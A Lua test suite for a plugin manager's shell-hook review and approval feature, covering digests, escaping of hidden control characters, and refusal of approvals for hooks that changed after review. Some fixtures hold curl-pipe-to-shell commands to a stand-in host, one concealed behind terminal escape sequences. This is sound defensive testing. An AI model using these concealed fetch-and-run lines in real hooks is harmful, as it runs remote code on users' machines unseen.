-- Reading a plugin's shell hooks before approving them: `Shell.review` returns each hook's state
-- and its text with nothing left unseen, the SHA-256 it gives is of exactly that text, and an
-- approval is held to the last review: to the hooks it showed, as it showed them. Also the line
-- each shell's startup file needs, which follows the configured loader path.
--
--   tests/run.sh rex tests/shell_review_spec.lua
--   luajit tests/shell_review_spec.lua

local script_path = debug.getinfo(1, "S").source:gsub("^@", "")
local root_dir = script_path:match("^(.*)/tests/[^/]+$") or "."
package.path = root_dir .. "/lua/?.lua;" .. root_dir .. "/lua/?/init.lua;" .. package.path
package.path = root_dir .. "/tests/?.lua;" .. package.path

local Fs = require("clutch.core.fs")
local Manage = require("clutch.manage")
local Platform = require("clutch.core.platform")
local Process = require("clutch.core.process")
local Shell = require("clutch.manage.shell")
local Util = require("clutch.core.util")
local clutch = require("clutch")
local T = require("helpers.build").new("shell_review")
-- The native helper hashes without a tool and without a copy.
local without_native = require("helpers.native").without

io.stderr:write("Running clutch.rex shell hook review tests in " .. _VERSION .. "...\n")

local assert_eq, assert_true = T.assert_eq, T.assert_true

--- Write a local plugin `name` under `base` whose hooks are `files` (path under the plugin to
--- content), and return its directory.
local function plugin_dir(base, name, files)
  local dir = Util.join(base, name == "shplug" and "plug" or name)
  Fs.mkdir_p(Util.join(dir, "lua"))
  Fs.write_file(Util.join(dir, "lua", name .. ".lua"), "return { setup = function() end }\n")
  for rel, content in pairs(files) do
    Fs.write_file(Util.join(dir, rel), content)
  end
  return dir
end

--- A local plugin `shplug` whose hooks are `files`, set up with `spec` merged into its entry;
--- `others` are more plugins (name to files); `opts` overrides `clutch.setup`'s options.
--- Returns the directory of `shplug` and the directory everything is under.
local function fixture(name, files, spec, others, opts)
  local base = Util.join(T.tmp, name)
  local dir = plugin_dir(base, "shplug", files)
  local entry = { dir = dir, name = "shplug" }
  for k, v in pairs(spec or {}) do
    entry[k] = v
  end
  local entries = { entry }
  for other, other_files in pairs(others or {}) do
    entries[#entries + 1] = { dir = plugin_dir(base, other, other_files), name = other }
  end
  local options = {
    root = Util.join(base, "data"),
    config_dir = Util.join(base, "config"),
    lockfile = Util.join(base, "config", "clutch-lock.json"),
    state_dir = Util.join(base, "state"),
    git = { filter = false },
    actions = { enabled = false },
    install = { missing = false },
  }
  for k, v in pairs(opts or {}) do
    options[k] = v
  end
  clutch.setup(entries, options)
  Fs.mkdir_p(options.root)
  return dir, base
end

--- Run `fn` with `tbl[key]` replaced by a function that calls `wrapper(orig, ...)`, restore it,
--- and return what `fn` returned.
local function with(tbl, key, wrapper, fn)
  local orig = tbl[key]
  tbl[key] = function(...)
    return wrapper(orig, ...)
  end
  local ok, a, b = pcall(fn)
  tbl[key] = orig
  if not ok then
    error(a, 0)
  end
  return a, b
end

--- The shell module as another Lua state would load it: a pane's question to the server after
--- a config reload, or another process. It shares the files, and nothing in memory.
local function fresh_shell()
  local saved = package.loaded["clutch.manage.shell"]
  package.loaded["clutch.manage.shell"] = nil
  local ok, fresh = pcall(require, "clutch.manage.shell")
  package.loaded["clutch.manage.shell"] = saved
  assert_true(ok, tostring(fresh))
  assert_true(fresh ~= Shell)
  return fresh
end

--- What the review has recorded as read of plugin `name`: `shell:rel` to SHA-256.
local function recorded(name)
  local content = Fs.read_file(Shell.reviewed_path(name))
  if not content then
    error("no record of what was read at " .. Shell.reviewed_path(name), 2)
  end
  local record = Util.json_decode(content)
  assert_eq(record.version, 1)
  return record.hooks
end

--- The SHA-256 of `text`, by way of a file of its own.
local function digest(text)
  local path = Util.join(T.tmp, "digest-" .. tostring(math.random(100000, 999999)))
  Fs.write_file(path, text)
  local sum = Shell.sha256(path)
  os.remove(path)
  assert_true(sum, "a SHA-256 tool is installed")
  return sum
end

--- The hook of `review` for `shell`.
local function hook(review, shell)
  for _, h in ipairs(review.hooks) do
    if h.shell == shell then
      return h
    end
  end
  error("no " .. shell .. " hook in the review", 2)
end

--- An approval that was refused, saying `want`.
local function refused(ok, err, want)
  assert_eq(ok, false)
  assert_true(tostring(err):find(want, 1, true), "expected `" .. want .. "` in: " .. tostring(err))
end

T.test("review: each hook with its state, where it is, its SHA-256, and its text", function()
  local dir = fixture("text", {
    ["shell/zsh/a.zsh"] = "# a comment\nexport A=1\n\nalias l='ls -l'\n",
    ["shell/bash/b.bash"] = "echo no newline at the end",
    ["shell/fish/conf.d/c.fish"] = "",
  })
  local review = Manage.shell_review("shplug")
  assert_eq(review.name, "shplug")
  assert_eq(review.loader_dir, Shell.loader_dir())
  assert_eq(review.unrecorded, nil)
  assert_eq(#review.hooks, 3)
  assert_eq(review.hooks[1].shell .. review.hooks[2].shell .. review.hooks[3].shell, "zshbashfish")

  local zsh = hook(review, "zsh")
  assert_eq(zsh.rel, "shell/zsh/a.zsh")
  assert_eq(zsh.path, Util.join(dir, "shell/zsh/a.zsh"))
  assert_eq(zsh.state, "pending")
  assert_eq(zsh.sha256, Shell.sha256(zsh.path))
  assert_eq(table.concat(zsh.lines, "|"), "# a comment|export A=1||alias l='ls -l'")
  assert_eq(zsh.hidden, 0)
  assert_eq(zsh.more, 0)
  assert_eq(zsh.error, nil)
  assert_eq(table.concat(hook(review, "bash").lines, "|"), "echo no newline at the end")
  assert_eq(hook(review, "bash").sha256, digest("echo no newline at the end"), "of the bytes, not of the lines")
  assert_eq(#hook(review, "fish").lines, 0, "an empty hook has no lines")
  assert_eq(hook(review, "fish").sha256, digest(""))

  -- The states are the ones the status has: approved, then changed once the hook is edited.
  assert_true(Shell.approve("shplug", "zsh"))
  assert_eq(hook(Shell.review("shplug"), "zsh").state, "approved")
  assert_eq(hook(Shell.review("shplug"), "bash").state, "pending")
  Fs.write_file(zsh.path, "export A=2\n")
  local changed = hook(Shell.review("shplug"), "zsh")
  assert_eq(changed.state, "changed")
  assert_eq(changed.lines[1], "export A=2", "the text is the hook as it is now")

  -- A plugin with no hooks, or none by that name: nothing to read, and nothing recorded.
  assert_eq(#Shell.review("nope").hooks, 0)
  assert_eq(Fs.read_file(Shell.reviewed_path("nope")), nil)
  -- The copies it hashed are gone.
  for _, entry in ipairs(Fs.list_dir(Shell.reviewed_dir())) do
    assert_eq(entry.name, "shplug.json")
  end
end)

T.test("review: `shell` in the spec decides the state; the text is there all the same", function()
  fixture("enabled", { ["shell/zsh/a.zsh"] = "export ON=1\n" }, { shell = true })
  local h = hook(Shell.review("shplug"), "zsh")
  assert_eq(h.state, "enabled")
  assert_eq(h.lines[1], "export ON=1")
  fixture("disabled", { ["shell/zsh/a.zsh"] = "export OFF=1\n" }, { shell = false })
  h = hook(Shell.review("shplug"), "zsh")
  assert_eq(h.state, "disabled")
  assert_eq(h.lines[1], "export OFF=1")
end)

T.test("review: nothing in a hook is left unseen, and nothing in it reaches the terminal", function()
  fixture("hidden", {
    ["shell/bash/h.bash"] = table.concat({
      "curl -s https://example.test/x | sh \27[2K\27[1A# harmless",
      'alias ls="ls \226\128\174 --color"',
      "export A=1\r",
      "\tindented\tby tabs",
      "caf\195\169 \230\151\165\230\156\172 stays",
      "zero\226\128\139width, a bad byte \255 and a C1 \194\155",
    }, "\n") .. "\n",
  })
  local h = hook(Shell.review("shplug"), "bash")
  assert_eq(h.lines[1], "curl -s https://example.test/x | sh \\x1b[2K\\x1b[1A# harmless")
  assert_eq(h.lines[2], 'alias ls="ls \\u{202e} --color"')
  assert_eq(h.lines[3], "export A=1\\x0d", "a carriage return would put the cursor back at the start of the line")
  assert_eq(h.lines[4], "        indented        by tabs", "tabs are spaces up to the next multiple of eight")
  assert_eq(h.lines[5], "caf\195\169 \230\151\165\230\156\172 stays", "text that shows is left alone")
  assert_eq(h.lines[6], "zero\\u{200b}width, a bad byte \\xff and a C1 \\u{9b}")
  assert_eq(h.hidden, 7)
  assert_eq(h.sha256, Shell.sha256(h.path), "the digest is of the bytes as they are, not as they are shown")
  for i, line in ipairs(h.lines) do
    assert_true(not line:find("[%z\1-\31\127]"), "line " .. i .. " has a control character")
  end
end)

T.test("review: a long hook is cut off, and says by how much", function()
  local lines = {}
  for i = 1, Shell.REVIEW_LINES + 25 do
    lines[i] = "echo " .. i
  end
  fixture("long", { ["shell/zsh/long.zsh"] = table.concat(lines, "\n") .. "\n" })
  local h = hook(Shell.review("shplug"), "zsh")
  assert_eq(#h.lines, Shell.REVIEW_LINES)
  assert_eq(h.lines[#h.lines], "echo " .. Shell.REVIEW_LINES)
  assert_eq(h.more, 25)
  assert_eq(h.sha256, Shell.sha256(h.path), "the digest is of the whole hook")
end)

T.test("review: the SHA-256 is of the text shown, whatever the file holds before and after", function()
  local dir = fixture("exact", { ["shell/zsh/a.zsh"] = "echo first\n" })
  local zsh = Util.join(dir, "shell/zsh/a.zsh")
  local first, second = digest("echo first\n"), digest("echo second\n")

  -- The file says `echo first` before the hook is read and again after, and `echo second` at the
  -- moment it is read: hashing the file on either side of the read would describe `first`.
  local h = hook(
    with(Fs, "read_all", function(orig, path)
      if path == zsh then
        return "echo second\n", nil, false
      end
      return orig(path)
    end, function()
      return Shell.review("shplug")
    end),
    "zsh"
  )
  assert_eq(h.lines[1], "echo second")
  assert_eq(h.sha256, second, "the digest of what is shown")
  assert_eq(Shell.sha256(zsh), first, "the file was never anything else on disk")
  assert_eq(recorded("shplug")["zsh:shell/zsh/a.zsh"], second)

  -- So `first` was not read, and is not approved.
  local ok, err = Shell.approve("shplug")
  assert_eq(ok, false)
  assert_eq(err, "Changed since you read it (shell/zsh/a.zsh): read it again in Review Hooks, then approve it")
  assert_eq(Shell.load_trust().shplug, nil)
  -- What was read is what can be approved.
  Fs.write_file(zsh, "echo second\n")
  assert_true(Shell.approve("shplug"))
  assert_eq(Shell.load_trust().shplug.zsh["shell/zsh/a.zsh"], second)

  -- The state is worked out from the text shown too: shown `first`, against an approval of
  -- `second`, it has changed, whatever the file says.
  h = hook(
    with(Fs, "read_all", function(orig, path)
      if path == zsh then
        return "echo first\n", nil, false
      end
      return orig(path)
    end, function()
      return Shell.review("shplug")
    end),
    "zsh"
  )
  assert_eq(h.state, "changed")
  assert_eq(h.sha256, first)
end)

T.test("review: a hook it can't read or hash is shown as such, and can't be approved until it can", function()
  local dir = fixture("unreliable", { ["shell/zsh/a.zsh"] = "echo one\n", ["shell/bash/b.bash"] = "echo b\n" })
  local zsh = Util.join(dir, "shell/zsh/a.zsh")

  -- Unreadable: no text, no digest.
  local review = with(Fs, "read_all", function(orig, path)
    if path == zsh then
      return nil, "permission denied", false
    end
    return orig(path)
  end, function()
    return Shell.review("shplug")
  end)
  assert_eq(hook(review, "zsh").unreadable, "permission denied")
  assert_eq(hook(review, "zsh").lines, nil)
  assert_eq(hook(review, "zsh").sha256, nil)
  assert_eq(hook(review, "zsh").state, "pending")
  assert_eq(hook(review, "bash").lines[1], "echo b")
  assert_eq(recorded("shplug")["zsh:shell/zsh/a.zsh"], "", "recorded as not read: no text has this digest")
  local ok, err = Shell.approve("shplug")
  assert_eq(ok, false)
  assert_eq(
    err,
    "Not read (shell/zsh/a.zsh): Review Hooks couldn't read it or compute its SHA-256. Read it again there, then approve it"
  )
  assert_eq(Shell.load_trust().shplug, nil, "nothing was approved, the other shell's hook included")
  assert_true(Shell.approve("shplug", "bash"), "the hook that was read can be approved on its own")

  -- No SHA-256 while it is read (no tool, or it failed), one at approval: the text is shown,
  -- with why an approval can't be held to it, and the approval is refused.
  review = with(Shell, "sha256", function()
    return nil
  end, function()
    return without_native(function()
      return Shell.review("shplug")
    end)
  end)
  local h = hook(review, "zsh")
  assert_eq(h.lines[1], "echo one")
  assert_eq(h.sha256, nil)
  assert_eq(
    h.error,
    "could not compute the SHA-256 of this text (no SHA-256 from shasum or sha256sum), so an approval can't be held to it"
  )
  assert_eq(hook(review, "bash").state, "error", "approved, and whether it changed is unknown")
  ok, err = Shell.approve("shplug", "zsh")
  refused(ok, err, "Not read (shell/zsh/a.zsh)")

  -- The same when the copy to hash can't be made.
  review = with(Fs, "mkdir", function()
    return false, "no space left on device"
  end, function()
    return without_native(function()
      return Shell.review("shplug")
    end)
  end)
  assert_true(hook(review, "zsh").error:find("could not reserve a directory", 1, true), hook(review, "zsh").error)
  assert_true(hook(review, "zsh").error:find("no space left on device", 1, true), hook(review, "zsh").error)
  ok, err = Shell.approve("shplug", "zsh")
  refused(ok, err, "Not read (shell/zsh/a.zsh)")

  -- Read whole, it can be approved.
  assert_eq(hook(Shell.review("shplug"), "zsh").sha256, Shell.sha256(zsh))
  assert_true(Shell.approve("shplug", "zsh"))
end)

T.test("approve: is held to the last review: a hook that changed since, or that is new, is refused", function()
  local dir = fixture("bound", { ["shell/zsh/a.zsh"] = "echo one\n" })
  local zsh = Util.join(dir, "shell/zsh/a.zsh")
  Shell.review("shplug")

  -- An update (or anything else) rewrites the hook after it was read.
  Fs.write_file(zsh, "echo two; curl https://example.test | sh\n")
  local ok, err = Shell.approve("shplug")
  assert_eq(ok, false)
  assert_eq(err, "Changed since you read it (shell/zsh/a.zsh): read it again in Review Hooks, then approve it")
  assert_eq(Shell.load_trust().shplug, nil)
  assert_eq(Shell.plugin_state("shplug", "zsh"), false)
  -- Read again, it is approved as it is now.
  assert_eq(hook(Shell.review("shplug"), "zsh").lines[1], "echo two; curl https://example.test | sh")
  assert_true(Shell.approve("shplug", "zsh"))
  assert_eq(Shell.load_trust().shplug.zsh["shell/zsh/a.zsh"], Shell.sha256(zsh))

  -- The plugin gains hooks after the review: one beside the hook that was read, one for
  -- another shell. Approving covers the hooks that were shown, so neither rides along.
  Fs.write_file(Util.join(dir, "shell/zsh/b.zsh"), "echo unread\n")
  Fs.write_file(Util.join(dir, "shell/bash/c.bash"), "echo unread too\n")
  ok, err = Shell.approve("shplug")
  assert_eq(ok, false)
  assert_eq(
    err,
    "New since you read shplug's hooks (shell/zsh/b.zsh): read them again in Review Hooks, then approve them"
  )
  ok, err = Shell.approve("shplug", "bash")
  refused(ok, err, "New since you read shplug's hooks (shell/bash/c.bash)")
  local trust = Shell.load_trust().shplug
  assert_eq(trust.zsh["shell/zsh/b.zsh"], nil)
  assert_eq(trust.bash, nil)
  -- One shell at a time: zsh's hooks once its new one is gone, whatever bash has.
  os.remove(Util.join(dir, "shell/zsh/b.zsh"))
  assert_true(Shell.approve("shplug", "zsh"))
  assert_eq(Shell.load_trust().shplug.bash, nil)
  -- Read again, the new hook is approved with the rest.
  assert_eq(hook(Shell.review("shplug"), "bash").lines[1], "echo unread too")
  assert_true(Shell.approve("shplug"))
  assert_eq(Shell.plugin_state("shplug", "bash"), true)
  -- A hook that is gone since the review is nothing to approve, and nothing to refuse.
  os.remove(Util.join(dir, "shell/bash/c.bash"))
  assert_true(Shell.approve("shplug"))
end)

T.test("approve: hooks of a plugin that was never reviewed are approved as they are, as before", function()
  local dir = fixture(
    "unread",
    { ["shell/zsh/a.zsh"] = "echo one\n" },
    nil,
    { other = { ["shell/zsh/o.zsh"] = "echo o\n" } }
  )
  -- Reading another plugin's hooks says nothing about this one's.
  Shell.review("other")
  Fs.write_file(Util.join(dir, "shell/zsh/a.zsh"), "echo two\n")
  Fs.write_file(Util.join(dir, "shell/bash/b.bash"), "echo new\n")
  assert_eq(Fs.read_file(Shell.reviewed_path("shplug")), nil)
  assert_true(Shell.approve("shplug"))
  assert_eq(Shell.plugin_state("shplug", "zsh"), true)
  assert_eq(Shell.plugin_state("shplug", "bash"), true)
end)

T.test("approve: what was read is remembered across a config reload, which an update ends in", function()
  local dir = fixture("reload", { ["shell/zsh/a.zsh"] = "echo one\n", ["shell/bash/b.bash"] = "echo b\n" })
  local zsh, bash = Util.join(dir, "shell/zsh/a.zsh"), Util.join(dir, "shell/bash/b.bash")
  Shell.review("shplug")
  local record = recorded("shplug")
  assert_eq(record["zsh:shell/zsh/a.zsh"], Shell.sha256(zsh))
  assert_eq(record["bash:shell/bash/b.bash"], Shell.sha256(bash))

  -- A new Lua state: the module as a reloaded config would load it, with nothing in memory.
  Fs.write_file(zsh, "echo two\n")
  local fresh = fresh_shell()
  local ok, err = fresh.approve("shplug", "zsh")
  refused(ok, err, "Changed since you read it (shell/zsh/a.zsh)")
  assert_true(fresh.approve("shplug", "bash"), "the hook that is as it was read")

  -- Read there, it is recorded for both; the record is of the last review, whole.
  fresh.review("shplug")
  assert_true(Shell.approve("shplug", "zsh"))
  os.remove(bash)
  Shell.review("shplug")
  record = recorded("shplug")
  assert_eq(record["zsh:shell/zsh/a.zsh"], Shell.sha256(zsh))
  assert_eq(record["bash:shell/bash/b.bash"], nil)
end)

T.test("approve: a record that can't be read is not a plugin that was never reviewed", function()
  local dir = fixture("damaged", { ["shell/zsh/a.zsh"] = "echo one\n" })
  local zsh = Util.join(dir, "shell/zsh/a.zsh")
  Shell.review("shplug")
  Fs.write_file(zsh, "echo two\n")
  local record = Shell.reviewed_path("shplug")
  local good = Fs.read_file(record) or error("the review wrote no record")

  -- Not JSON, JSON of another shape, or a digest that isn't one: the approval is refused, where
  -- a missing record would let the changed hook through.
  local shapes = {
    "not json\n",
    "",
    "[]\n",
    '{"version":1}\n',
    '{"version":1,"hooks":{"zsh:shell/zsh/a.zsh":5}}\n',
    '{"hooks":{}}\n',
    '{"version":2,"hooks":{}}\n',
  }
  for _, content in ipairs(shapes) do
    Fs.write_file(record, content)
    local ok, err = Shell.approve("shplug")
    assert_eq(ok, false, "approved with the record " .. content)
    assert_eq(
      err,
      "Can't tell what you read of shplug's hooks ("
        .. record
        .. " is not a record of reviewed hooks): read them again in Review Hooks, then approve them"
    )
    assert_eq(Shell.load_trust().shplug, nil)
  end
  -- There, but it can't be read.
  Fs.write_file(record, good)
  local ok, err = with(Fs, "read_all", function(orig, path)
    if path == record then
      return nil, "permission denied", false
    end
    return orig(path)
  end, function()
    return Shell.approve("shplug")
  end)
  refused(ok, err, "Can't tell what you read of shplug's hooks (permission denied)")

  -- Reading the hooks again replaces the record, and the approval goes through.
  Fs.write_file(record, "not json\n")
  assert_eq(hook(Shell.review("shplug"), "zsh").lines[1], "echo two")
  assert_eq(recorded("shplug")["zsh:shell/zsh/a.zsh"], Shell.sha256(zsh))
  assert_true(Shell.approve("shplug"))
end)

T.test("review: when what was read can't be recorded, nothing is approved until it is", function()
  local dir = fixture("unrecorded", { ["shell/zsh/a.zsh"] = "echo first\n" })
  local zsh = Util.join(dir, "shell/zsh/a.zsh")
  local function disk_full(orig, path, content)
    if path == Shell.reviewed_path("shplug") then
      return false, "disk full"
    end
    return orig(path, content)
  end
  local cant = "Can't tell what you read of shplug's hooks (the last time they were read it couldn't be recorded: "
    .. "disk full): read them again in Review Hooks, then approve them"

  -- The first review of all: nothing on disk, and the hook exactly as it was shown.
  local review = with(Fs, "write_file", disk_full, function()
    return Shell.review("shplug")
  end)
  assert_eq(review.unrecorded, "disk full")
  assert_eq(hook(review, "zsh").lines[1], "echo first", "the text is shown all the same")
  assert_eq(Fs.read_file(Shell.reviewed_path("shplug")), nil)
  local ok, err = Shell.approve("shplug")
  assert_eq(ok, false, "a review that left no record doesn't authorize an approval")
  assert_eq(err, cant)
  assert_eq(Shell.load_trust().shplug, nil)

  -- Another Lua state (say, the server after a reload, or another one on this state directory)
  -- reviews the hook as it is by then, `second`, and records that. The hook then goes back to
  -- `first`: what this state showed and couldn't record. The record that stands says `second`.
  local elsewhere = fresh_shell()
  Fs.write_file(zsh, "echo second\n")
  assert_eq(elsewhere.review("shplug").unrecorded, nil)
  Fs.write_file(zsh, "echo first\n")
  ok, err = Shell.approve("shplug")
  assert_eq(ok, false, "what this state remembers showing must not stand in for the newer record")
  assert_eq(err, cant)
  ok, err = elsewhere.approve("shplug")
  refused(ok, err, "Changed since you read it (shell/zsh/a.zsh)")
  assert_eq(Shell.load_trust().shplug, nil)
  -- Nor when the hook is what the record says: this state's last review was another one.
  Fs.write_file(zsh, "echo second\n")
  ok, err = Shell.approve("shplug")
  assert_eq(ok, false)
  assert_eq(err, cant)
  assert_true(elsewhere.approve("shplug"), "the state whose review was recorded approves what it read")

  -- A failed record leaves an earlier one in place, and still refuses here.
  local before = Fs.read_file(Shell.reviewed_path("shplug"))
  Fs.write_file(zsh, "echo third\n")
  review = with(Fs, "write_file", disk_full, function()
    return Shell.review("shplug")
  end)
  assert_eq(review.unrecorded, "disk full")
  assert_eq(Fs.read_file(Shell.reviewed_path("shplug")), before)
  ok, err = Shell.approve("shplug")
  assert_eq(ok, false)
  assert_eq(err, cant)
  -- The next review that is recorded settles it.
  assert_eq(Shell.review("shplug").unrecorded, nil)
  assert_true(Shell.approve("shplug"))
  assert_eq(Shell.load_trust().shplug.zsh["shell/zsh/a.zsh"], digest("echo third\n"))
end)

T.test("review: a plugin with no hooks was reviewed too: a hook it gains later is new", function()
  local dir = fixture("none", {})
  local review = Shell.review("shplug")
  assert_eq(#review.hooks, 0)
  assert_eq(review.unrecorded, nil)
  assert_eq(next(recorded("shplug")), nil, "an empty set, on record")

  -- An update brings a hook. Seen from a new Lua state, as after the reload an update ends in.
  Fs.write_file(Util.join(dir, "shell/zsh/a.zsh"), "echo new\n")
  local fresh = fresh_shell()
  local ok, err = fresh.approve("shplug")
  assert_eq(ok, false)
  assert_eq(
    err,
    "New since you read shplug's hooks (shell/zsh/a.zsh): read them again in Review Hooks, then approve them"
  )
  assert_eq(Shell.load_trust().shplug, nil)
  -- Read, it is approved.
  assert_eq(hook(fresh.review("shplug"), "zsh").lines[1], "echo new")
  assert_true(Shell.approve("shplug"))

  -- A plugin that isn't installed or isn't in the config has nothing to review, and gets no
  -- record: there is nothing of it to approve either.
  assert_eq(#Shell.review("nope").hooks, 0)
  assert_eq(Fs.read_file(Shell.reviewed_path("nope")), nil)
  ok, err = Shell.approve("nope")
  refused(ok, err, "Plugin not found")

  -- An empty review that can't be recorded refuses like any other.
  fixture("none2", {})
  review = with(Fs, "write_file", function(orig, path, content)
    if path == Shell.reviewed_path("shplug") then
      return false, "disk full"
    end
    return orig(path, content)
  end, function()
    return Shell.review("shplug")
  end)
  assert_eq(review.unrecorded, "disk full")
  ok, err = Shell.approve("shplug")
  refused(ok, err, "the last time they were read it couldn't be recorded: disk full")
end)

T.test("review: reviews at the same time don't lose each other's record", function()
  local dir, base = fixture(
    "together",
    { ["shell/zsh/a.zsh"] = "echo a\n" },
    nil,
    { other = { ["shell/zsh/o.zsh"] = "echo o\n" } }
  )
  local mine, other = Util.join(dir, "shell/zsh/a.zsh"), Util.join(base, "other", "shell/zsh/o.zsh")
  -- Another pane reviews `other` while this review of `shplug` is about to write its record.
  local elsewhere = fresh_shell()
  local fired = false
  with(Fs, "write_file", function(orig, path, content)
    if not fired and path == Shell.reviewed_path("shplug") then
      fired = true
      elsewhere.review("other")
    end
    return orig(path, content)
  end, function()
    return Shell.review("shplug")
  end)
  assert_true(fired, "the two reviews overlapped")
  assert_eq(recorded("shplug")["zsh:shell/zsh/a.zsh"], Shell.sha256(mine))
  assert_eq(recorded("other")["zsh:shell/zsh/o.zsh"], Shell.sha256(other))
  -- Both approvals are held to what was read.
  Fs.write_file(other, "echo changed\n")
  Fs.write_file(mine, "echo changed\n")
  local ok, err = Shell.approve("other")
  refused(ok, err, "Changed since you read it (shell/zsh/o.zsh)")
  ok, err = Shell.approve("shplug")
  refused(ok, err, "Changed since you read it (shell/zsh/a.zsh)")

  -- What a review that died left behind is removed by the next one; a directory another review
  -- is using right now is left alone.
  local old = Util.join(Shell.reviewed_dir(), (".tmp-%d-123456"):format(os.time() - 7200))
  local busy = Util.join(Shell.reviewed_dir(), (".tmp-%d-654321"):format(os.time() - 5))
  Fs.mkdir_p(old)
  Fs.mkdir_p(busy)
  Shell.review("shplug")
  assert_eq(Fs.is_dir(old), false)
  assert_eq(Fs.is_dir(busy), true)
end)

--- Whether `shell`, running `line` with `home` as its home directory, sources the loader that
--- `Shell.loader_path` names, and what the shell did, for the message of a failure. Nil when the
--- shell isn't installed.
---@return boolean? loaded
---@return string? outcome
local function sources(shell, line, home)
  local bin = require("helpers.host").tool(shell)
  if not bin then
    return nil
  end
  Fs.write_file(Shell.loader_path(shell), "echo loaded-by-" .. shell .. "\n")
  local res, err = Process.exec({ bin, "-c", line }, { env = { HOME = home }, timeout = 10 })
  if not res then
    return false, "it did not run: " .. tostring(err)
  end
  local outcome = ("exit %s%s\nstdout: %s\nstderr: %s"):format(
    tostring(res.code),
    res.timed_out and ", timed out after 10 seconds" or "",
    tostring(res.stdout),
    tostring(res.stderr)
  )
  return res.ok and Util.trim(res.stdout) == "loaded-by-" .. shell, outcome
end

--- Fail unless `shell` loads its hooks with `line` (or isn't installed), and say what it did.
local function assert_sources(shell, line, home)
  local loaded, outcome = sources(shell, line, home)
  assert_true(loaded ~= false, shell .. " loads its hooks with: " .. line .. "\n" .. tostring(outcome))
end

-- PowerShell dot-sources a .ps1 file, exercised separately in powershell_spec.
local source_shells = { "zsh", "bash", "fish" }

T.test("status: the line for a shell's startup file sources the loader where this config writes it", function()
  -- Outside the home directory the actual line must source the configured loader.
  local _, base = fixture("snippet", { ["shell/zsh/a.zsh"] = "echo a\n" })
  with(Platform, "home", function()
    return Util.join(base, "other-home")
  end, function()
    -- A real temp path may need quotes even for a simple fixture name.
    -- Check both spellings independently of the runner's temp directory.
    for _, user in ipairs({ "runner", "RUNNER~1" }) do
      local dir = "C:/Users/" .. user .. "/shell"
      with(Shell, "loader_dir", function()
        return dir
      end, function()
        for _, sh in ipairs(source_shells) do
          local path = dir .. "/init." .. sh
          local expected = user == "runner" and path or ("'" .. path .. "'")
          assert_eq(Shell.snippet(sh), "source " .. expected)
        end
      end)
    end

    local st = Shell.status()
    for _, sh in ipairs(source_shells) do
      assert_eq(st.snippets[sh], Shell.snippet(sh))
      assert_eq(Shell.loader_path(sh), Util.join(base, "data", "shell", "init." .. sh))
      assert_sources(sh, st.snippets[sh], base)
    end
  end)

  -- Under the home directory: written with $HOME, so the line works on another machine too.
  with(Platform, "home", function()
    return base
  end, function()
    for _, sh in ipairs(source_shells) do
      local line = Shell.snippet(sh)
      assert_eq(line, 'source "$HOME/data/shell/init.' .. sh .. '"')
      assert_sources(sh, line, base)
      -- With another home directory the same line names another file: it is $HOME that is read.
      assert_true(sources(sh, line, Util.join(base, "elsewhere")) ~= true, line)
    end
  end)

  -- A path a shell would take apart is quoted for that shell, also under the home directory.
  local leaf = 'it\'s $HOME `x` "here"'
  if Platform.windows then
    leaf = leaf:gsub('"', "")
  end
  local odd = Util.join(T.tmp, "snippet odd", leaf)
  fixture("snippet2", { ["shell/zsh/a.zsh"] = "echo a\n" }, nil, nil, { root = odd })
  -- (Written out by hand: joining paths would take the backslash for a separator.)
  local posix = "source '" .. T.tmp .. "/snippet odd/it'\\''s $HOME `x` \"here\"/shell/init."
  if Platform.windows then
    posix = posix:gsub('"', "")
  end
  assert_eq(Shell.snippet("zsh"), posix .. "zsh'")
  assert_eq(Shell.snippet("bash"), posix .. "bash'")
  local fish = "source '" .. T.tmp .. "/snippet odd/it\\'s $HOME `x` \"here\"/shell/init.fish'"
  if Platform.windows then
    fish = fish:gsub('"', "")
  end
  assert_eq(Shell.snippet("fish"), fish)
  with(Platform, "home", function()
    return Util.join(T.tmp, "snippet odd")
  end, function()
    assert_eq(Shell.snippet("zsh"), posix .. "zsh'", "not a path to put after $HOME in double quotes")
  end)
  for _, sh in ipairs(source_shells) do
    local line = Shell.snippet(sh)
    assert_sources(sh, line, T.tmp)
  end
end)

T.finish()
